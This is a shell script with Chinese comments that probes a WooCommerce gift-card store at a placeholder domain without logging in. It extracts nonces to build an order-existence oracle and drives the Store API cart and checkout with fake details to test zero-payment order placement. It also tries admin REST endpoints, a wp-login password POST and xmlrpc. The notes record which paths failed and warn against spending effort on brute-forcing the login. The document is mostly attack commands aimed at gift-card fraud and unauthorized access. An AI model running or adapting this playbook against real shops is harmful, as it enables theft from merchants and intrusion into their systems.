# WooCommerce 礼品卡站匿名面：订单存在性 oracle + Store API 置单失败边界
# 前置：出网可达目标；经代理（本环境 http://127.0.0.1:7891）；无需账号/登录
# track-order 的 nonce 必须先 GET /track-order/ 一次取出（每次页面刷新可能变）
PX=http://127.0.0.1:7891
TARGET=https://target189.example.com

# - 1) 拿查单页 + nonce -
curl -s -x $PX "$TARGET/track-order/" -o t1.html -w '[%{http_code} %{size_download}B]\n'
NONCE=$(grep -oP 'name="woocommerce-order-tracking-nonce" value="\K[^"]+' t1.html)
# 验证 nonce 已取到（形如 3fbc96d9f3，10 位 hex）
echo "nonce=$NONCE"

# - 2) 三态判据：订单存在性 oracle -
# 2a 单号+邮箱都给齐、但都不存在 -> "Sorry, the order could not be found..." (证明查询分支执行)
curl -s -x $PX -X POST "$TARGET/track-order/" \
 --data-urlencode 'orderid=1234' \
 --data-urlencode 'order_email=test@example.com' \
 --data-urlencode "woocommerce-order-tracking-nonce=$NONCE" \
 --data-urlencode '_wp_http_referer=/track-order/' -o t2.html -w '[%{http_code}]\n'
# 2b 缺 email -> "Please enter a valid email address" (参数校验先于查询)
curl -s -x $PX -X POST "$TARGET/track-order/" \
 --data-urlencode 'orderid=1234' \
 --data-urlencode "woocommerce-order-tracking-nonce=$NONCE" -o t2b.html -w '[%{http_code}]\n'
# 2c 缺 orderid -> "Please enter a valid order ID"
curl -s -x $PX -X POST "$TARGET/track-order/" \
 --data-urlencode 'order_email=test@example.com' \
 --data-urlencode "woocommerce-order-tracking-nonce=$NONCE" -o t2c.html -w '[%{http_code}]\n'
grep -oE 'Sorry, the order could not be found|Please enter a valid email address|Please enter a valid order ID|Details for order #?[0-9]+' t2.html t2b.html t2c.html

# - 3) Store API 匿名购物车（能加购 ≠ 能下单） -
# 3a 取 Nonce / Cart-Token 响应头
curl -s -x $PX -D cart.hdr -o cart.json "$TARGET/wp-json/wc/store/cart" -w '[%{http_code}]\n'
SNONCE=$(grep -i '^nonce:' cart.hdr | tr -d '\r' | awk '{print $2}')
CTOKEN=$(grep -i '^cart-token:' cart.hdr | tr -d '\r' | awk '{print $2}')
# 3b 加购（product id 先取 /wp-json/wc/store/products）
curl -s -x $PX -X POST "$TARGET/wp-json/wc/store/cart/add-item" \
 -H "Nonce: $SNONCE" -H "Cart-Token: $CTOKEN" -H 'Content-Type: application/json' \
 -d '{"id":18176,"quantity":1}' -o add1.json -w '[%{http_code}]\n' # 期望 201
# 3c 填假邮箱算总价（证明可走到支付前一步）
curl -s -x $PX -X POST "$TARGET/wp-json/wc/store/cart/update-customer" \
 -H "Nonce: $SNONCE" -H "Cart-Token: $CTOKEN" -H 'Content-Type: application/json' \
 -d '{"billing_address":{"email":"test@example.com"},"shipping_address":{"email":"test@example.com"}}' -o uc.json -w '[%{http_code}]\n' # 200 + totals

# - 4) 置单面判死（核心结论） -
curl -s -x $PX -X POST "$TARGET/wp-json/wc/store/checkout" \
 -H "Nonce: $SNONCE" -H "Cart-Token: $CTOKEN" -H 'Content-Type: application/json' \
 -d '{"billing_address":{"email":"test@example.com"},"payment_method":"nowpayments"}' -o co.json -w '[%{http_code}]\n'
# 期望 403 {"code":"woocommerce_rest_checkout_disabled","message":"Direct API checkout is disabled. Please complete your purchase on the checkout page."}
cat co.json

# - 5) 旁证：后台/订单数据面不可达 -
curl -s -x $PX "$TARGET/wp-json/wc/v3/orders" -w ' [%{http_code}]\n' # 401 wc_rest_cannot_view
curl -s -x $PX "$TARGET/wp-json/wc-analytics/orders" -w ' [%{http_code}]\n' # 401
curl -s -x $PX -X POST "$TARGET/wp-login.php" -d 'log=admin&pwd=XXXXXXXX' -o login.html -w ' [%{http_code}]\n' # 401 + Jetpack Protect "Prove your humanity"
curl -s -x $PX -X POST "$TARGET/xmlrpc.php" -w ' [%{http_code}]\n' # 403

# - 判据汇总 -
# · 三态文案各自出现 => 存在性 oracle 成立；但存在性判据是 orderid 与 order_email「同时匹配」，
# 单独枚举自增 orderid（email 随意）永远落到 "could not be found"，无法区分「单不存在」与「单存在但邮箱错」，
# 故不构成可枚举 IDOR，且命中仅回显状态、不含卡码/卡号。
# · add-item 201 只表示可写购物车会话，不代表能置单；必须看 checkout 是否 403。
# · checkout 403 rest_checkout_disabled = 官方在 API 层关闭，零付款置单不可达（资金面零产出）。
#
# - 失败/误判常见原因 -
# · nonce 过期或缺失 -> POST 被 WP 非ce 校验丢弃（仍 200 但不出现三态文案之一），先重新 GET /track-order/ 取 nonce。
# · Store API 路径：新版为 /wp-json/wc/store/（旧版 /wp-json/wc/store/v1/），用 /wp-json/ 列命名空间确认。
# · 缺 Cart-Token 头 -> 每次 add-item 落在不同车；需从 cart 响应头取并在后续请求带上。
# · 加购成功就下结论「可零元购」是错的：checkout 被服务端关闭时仍无置单面。
# · Jetpack Protect 数学验证挡住后台口令爆，不要在登录面上浪费配额。